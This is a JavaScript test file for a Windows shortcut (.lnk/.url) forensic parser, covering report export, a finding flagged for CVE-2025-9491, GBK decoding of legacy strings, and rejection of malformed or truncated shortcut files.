test('exportJson and exportMarkdown produce valid structured reports', () => {
  const sample = createDemoSample('cve2025');
  const rep = parseShortcut(sample.bytes, { fileName: sample.fileName });

  const jsonStr = exportJson(rep, sample.fileName);
  const parsedJson = JSON.parse(jsonStr);
  assert.equal(parsedJson.fileName, sample.fileName);
  assert.equal(parsedJson.fileSha256, rep.fileSha256);
  assert.equal(parsedJson.audit.levelName, 'Critical');

  const md = exportMarkdown(rep, sample.fileName);
  assert.ok(md.includes(`# LnkAssistant Forensic Report — \`${sample.fileName}\``));
  assert.ok(md.includes('## Security Findings'));
  assert.ok(md.includes('`CVE-2025-9491`'));
  assert.ok(md.includes('## Header'));
  assert.ok(md.includes(rep.fileSha256));
});

// =========================================================================
// 8. Legacy ANSI Encoding Decoding & Candidate Detection
// =========================================================================
test('Legacy ANSI (non-Unicode) .lnk decodes GBK bytes and suggests encodings', () => {
  assert.ok(LEGACY_ENCODINGS.some((e) => e.encoding === 'gbk'));
  assert.ok(RISK_LEVEL_NAMES.includes('Critical'));

  // "测试" in GBK: 0xB2 0xE2 0xCA 0xD4
  const gbkBytes = new Uint8Array([0xb2, 0xe2, 0xca, 0xd4]);
  const lnk = new RawBuilder();
  lnk.bytes(LNK_SIGNATURE);
  lnk.u32(0x04 | 0x08); // Name + RelativePath, NO Unicode (0x80 = 0)
  lnk.u32(0x80); // Normal
  lnk.zeros(28);
  lnk.u32(0).u32(1).u16(0).zeros(10);
  // Description (ANSI counted string)
  lnk.u16(gbkBytes.length).bytes(gbkBytes);
  // RelativePath (ANSI counted string)
  const rel = 'app.exe';
  lnk.u16(rel.length).ascii(rel);
  lnk.u32(0); // terminal

  const bytes = lnk.toUint8Array();
  const rep = parseLnk(bytes, { encoding: 'gbk' });
  assert.equal(rep.link.description, '测试');
  assert.equal(rep.hasLegacyNonAscii, true);
  assert.ok(rep.legacyCandidates.length > 0);
  const direct = detectLegacyEncodings([gbkBytes]);
  assert.ok(direct.some((c) => c.encoding === 'gbk' && c.preview === '测试'));
  assertValidSpans(rep, bytes, 'legacy-gbk');
});

// =========================================================================
// 9. Malformed / Truncated / Invalid Input Rejection
// =========================================================================
test('Malformed and truncated .lnk/.url inputs are cleanly rejected', () => {
  // Too short / wrong signature
  assert.throws(() => parseLnk(new Uint8Array(10)), /Invalid Shell Link header/);
  assert.throws(() => parseLnk(new Uint8Array(76)), /Invalid Shell Link header/);

  // Oversized limit
  const valid = generateLnk({ target: 'C:\\Windows\\notepad.exe' });
  assert.throws(() => parseLnk(valid, { maxMiB: 0 }), /size limit/);

  // Truncated IDList (declares 100 bytes, ends right away)
  const badIdList = new RawBuilder();
  badIdList.bytes(LNK_SIGNATURE).u32(0x01).zeros(52).u16(100).u16(10);
  assert.throws(() => parseLnk(badIdList.toUint8Array()));

  // IDList missing terminator 0x0000
  const noTermIdList = new RawBuilder();
  noTermIdList.bytes(LNK_SIGNATURE).u32(0x01).zeros(52);
  noTermIdList.u16(4).u16(4).u8(0x1f).u8(0x00); // item length 4, no 0x0000 terminator
  assert.throws(() => parseLnk(noTermIdList.toUint8Array()));

  // Invalid LinkInfo header size (h = 12)
  const badLinkInfo = new RawBuilder();
  badLinkInfo.bytes(LNK_SIGNATURE).u32(0x02).zeros(52);
  badLinkInfo.u32(28).u32(12).zeros(20);
  assert.throws(() => parseLnk(badLinkInfo.toUint8Array()));

  // Truncated StringData
  const badStrings = new RawBuilder();
  badStrings.bytes(LNK_SIGNATURE).u32(0x84).zeros(52).u16(50).ascii('short');
  assert.throws(() => parseLnk(badStrings.toUint8Array()));

  // Invalid ExtraData block size (6 is >= 4 and < 8)
  const badExtra = new RawBuilder();
  badExtra.bytes(valid.subarray(0, valid.length - 4)).u32(6).u16(0);
  assert.throws(() => parseLnk(badExtra.toUint8Array()), /Invalid or excessive extra data/);

  // Invalid generateLnk inputs
  assert.throws(() => generateLnk({ target: '' }));
  assert.throws(() => generateLnk({ target: '"C:\\Windows\\notepad.exe"' }));
  assert.throws(() => generateLnk({ target: 'C:\\Windows\\notepad.exe', show: 9 }));
  assert.throws(() => generateLnk({ target: '\\\\serveronly' }));
  assert.throws(() => generateLnk({ target: 'foo:bar.exe' }));

  // Invalid .url inputs
  assert.throws(() => parseUrl(new TextEncoder().encode('not an ini file at all')));
  assert.throws(() => generateUrl({ url: '   ' }));
});
